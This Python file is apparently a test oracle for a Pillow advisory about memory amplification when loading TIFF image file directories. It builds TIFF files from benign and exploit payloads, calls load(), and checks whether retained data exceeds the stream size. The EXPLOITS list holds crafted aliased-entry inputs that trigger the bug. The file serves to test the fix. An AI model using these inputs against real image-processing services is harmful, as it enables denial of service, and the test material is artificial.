"""GHSA-wqgw-9xfh-qf2g: memory amplification in ImageFileDirectory_v2.load().

Every IFD entry whose value is stored out of line is read into its own bytes
object. On the vulnerable release nothing limits the total, so N entries that
all point at the same region keep N copies of it. The fix stops once the total
out-of-line data would exceed the length of the stream.

Effect judged: the out-of-line bytes kept in the directory's _tagdata, compared
with the length of the stream they were read from. A well-formed IFD can never
keep more out-of-line data than the stream holds.
"""

import hashlib
import io
import struct
import warnings

PAYLOAD_DESCRIPTION = (
    "One TIFF image file directory (IFD), as either "
    "(a) a hex string holding a whole TIFF file (header whose offset points at the IFD), or "
    "(b) an object {\"endian\": \"II\"|\"MM\" (default II), "
    "\"entries\": [{\"tag\": int, \"type\": int, \"count\": int, and one of "
    "\"value\": int (packed inline as a 32-bit word), \"raw\": 4-byte hex inline, "
    "\"at\": offset relative to the data area, \"offset\": absolute file offset}], "
    "\"data\": hex bytes placed right after the IFD, "
    "\"alias\": int (optional, extra BYTE entries with distinct private tag numbers, each "
    "claiming the whole file after byte 1)}. The oracle builds the file, creates "
    "ImageFileDirectory_v2(header) and calls load() on a BytesIO positioned at the IFD."
)

BENIGN = [
    {"entries": [{"tag": 256, "type": 3, "count": 1, "value": 16},
                 {"tag": 257, "type": 3, "count": 1, "value": 16}]},
    {"entries": [{"tag": 270, "type": 2, "count": 12, "at": 0}],
     "data": "68656c6c6f20776f726c6400"},
    {"entries": [{"tag": 305, "type": 2, "count": 8, "at": 0},
                 {"tag": 315, "type": 2, "count": 8, "at": 8}],
     "data": "50696c6c6f770000416c69636500000000"},
    {"entries": [{"tag": 282, "type": 5, "count": 1, "at": 0},
                 {"tag": 283, "type": 5, "count": 1, "at": 8},
                 {"tag": 296, "type": 3, "count": 1, "value": 2}],
     "data": "48000000010000004800000001000000"},
    {"endian": "MM",
     "entries": [{"tag": 274, "type": 3, "count": 1, "raw": "00060000"},
                 {"tag": 270, "type": 2, "count": 6, "at": 0}],
     "data": "6d6f746f720000"},
    {"entries": [{"tag": 700, "type": 99, "count": 1000, "value": 0},
                 {"tag": 256, "type": 4, "count": 1, "value": 1}]},
    {"entries": []},
    "49492a0008000000020000010300010000000400000001010300010000000400000000000000",
    {"entries": [{"tag": 270, "type": 2, "count": 0, "value": 0},
                 {"tag": 257, "type": 3, "count": 1, "value": 1}]},
    {"entries": [{"tag": 33432, "type": 2, "count": 8, "at": 0},
                 {"tag": 270, "type": 2, "count": 8, "at": 0}],
     "data": "28632920323032340000000000000000000000000000000000000000000000000000"},
    {"entries": [{"tag": 258, "type": 3, "count": 3, "at": 0},
                 {"tag": 277, "type": 3, "count": 1, "value": 3}],
     "data": "080008000800"},
    {"entries": [{"tag": 256, "type": 3, "count": 1, "value": 8},
                 {"tag": 270, "type": 2, "count": 8, "offset": 100000}]},
]

EXPLOITS = [
    {"alias": 64, "entries": [{"tag": 256, "type": 3, "count": 1, "value": 1}]},
    {"entries": [{"tag": 1000, "type": 1, "count": 50, "offset": 0},
                 {"tag": 1001, "type": 1, "count": 50, "offset": 0},
                 {"tag": 1002, "type": 7, "count": 50, "offset": 0}]},
    {"endian": "MM", "alias": 32},
]

_UNIT = {1: 1, 2: 1, 3: 2, 4: 4, 5: 8, 6: 1, 7: 1, 8: 2, 9: 4, 10: 8,
         11: 4, 12: 8, 13: 4, 16: 8, 17: 8, 18: 8}
_MAX_ALIAS = 2000


def _int(v, default=0):
    try:
        return int(v)
    except (TypeError, ValueError):
        return default


def _hex(v):
    if not isinstance(v, str):
        return b""
    try:
        return bytes.fromhex(v)
    except ValueError:
        return b""


def _build(payload):
    if isinstance(payload, str):
        return _hex(payload)
    if not isinstance(payload, dict):
        return b""
    endian = payload.get("endian", "II")
    if endian not in ("II", "MM"):
        endian = "II"
    e = "<" if endian == "II" else ">"
    entries = payload.get("entries") or []
    if not isinstance(entries, list):
        entries = []
    entries = [x for x in entries if isinstance(x, dict)][:4000]
    alias = max(0, min(_int(payload.get("alias", 0)), _MAX_ALIAS))
    data = _hex(payload.get("data", ""))
    n = len(entries) + alias
    data_start = 8 + 2 + 12 * n + 4
    total = data_start + len(data)
    body = b""
    used = set()
    for ent in entries:
        tag = _int(ent.get("tag")) & 0xFFFF
        typ = _int(ent.get("type")) & 0xFFFF
        count = _int(ent.get("count")) & 0xFFFFFFFF
        used.add(tag)
        if "raw" in ent:
            raw = _hex(ent.get("raw"))[:4].ljust(4, b"\0")
        elif "at" in ent:
            raw = struct.pack(e + "L", (data_start + _int(ent.get("at"))) & 0xFFFFFFFF)
        elif "offset" in ent:
            raw = struct.pack(e + "L", _int(ent.get("offset")) & 0xFFFFFFFF)
        else:
            raw = struct.pack(e + "L", _int(ent.get("value")) & 0xFFFFFFFF)
        body += struct.pack(e + "HHL", tag, typ, count) + raw
    t = 1000
    for _ in range(alias):
        while t in used:
            t += 1
        used.add(t)
        body += struct.pack(e + "HHLL", t & 0xFFFF, 1, (total - 1) & 0xFFFFFFFF, 1)
        t += 1
    head = endian.encode() + struct.pack(e + "HL", 42, 8)
    return head + struct.pack(e + "H", n & 0xFFFF) + body + b"\0\0\0\0" + data


def _layout(blob):
    """Return (endian, bigtiff, ifd_start, header) or None."""
    if len(blob) < 8 or blob[:2] not in (b"II", b"MM"):
        return None
    e = "<" if blob[:2] == b"II" else ">"
    big = blob[2] == 43 if blob[:2] == b"II" else blob[3] == 43
    if big:
        if len(blob) < 16:
            return None
        (start,) = struct.unpack(e + "Q", blob[8:16])
        return e, True, start, blob[:16]
    (start,) = struct.unpack(e + "L", blob[4:8])
    return e, False, start, blob[:8]


def setup(workdir):
    return {"workdir": workdir}


def invoke(func, ctx, payload):
    from PIL import TiffImagePlugin

    blob = _build(payload)
    lay = _layout(blob)
    if lay is None:
        raise ValueError("payload does not describe a TIFF stream")
    e, big, start, header = lay
    ifd = TiffImagePlugin.ImageFileDirectory_v2(ifh=header)
    fp = io.BytesIO(blob)
    fp.seek(start)
    with warnings.catch_warnings():
        warnings.simplefilter("ignore")
        if getattr(func, "__self__", None) is not None:
            func(fp)
        else:
            func(ifd, fp)
    inline_max = 8 if getattr(ifd, "_bigtiff", big) else 4
    tagdata = getattr(ifd, "_tagdata", {}) or {}
    tags = []
    held = 0
    for tag in sorted(tagdata):
        d = tagdata[tag]
        n = len(d) if isinstance(d, (bytes, bytearray)) else 0
        if n > inline_max:
            held += n
        digest = hashlib.sha256(bytes(d)).hexdigest()[:16] if n else ""
        tags.append([tag, ifd.tagtype.get(tag), n, digest])
    nxt = getattr(ifd, "next", None)
    return {"stream_size": len(blob), "held": held, "tags": tags,
            "next": nxt if isinstance(nxt, int) else None}


def exploited(ctx, payload, result):
    if not isinstance(result, dict):
        return False
    try:
        return int(result.get("held", 0)) > int(result.get("stream_size", 0))
    except (TypeError, ValueError):
        return False


def hostile(ctx, payload):
    blob = _build(payload)
    lay = _layout(blob)
    if lay is None:
        return False
    e, big, start, _ = lay
    try:
        if big:
            (n,) = struct.unpack(e + "Q", blob[start:start + 8])
            pos, esz, fmt, inline = start + 8, 20, "HHQ", 8
        else:
            (n,) = struct.unpack(e + "H", blob[start:start + 2])
            pos, esz, fmt, inline = start + 2, 12, "HHL", 4
    except struct.error:
        return False
    total = 0
    hlen = 12 if big else 8
    for _ in range(min(n, 200000)):
        ent = blob[pos:pos + esz]
        if len(ent) < esz:
            break
        _tag, typ, count = struct.unpack(e + fmt, ent[:hlen])
        size = count * _UNIT.get(typ, 0)
        if size > inline:
            total += size
        pos += esz
    return total > len(blob)
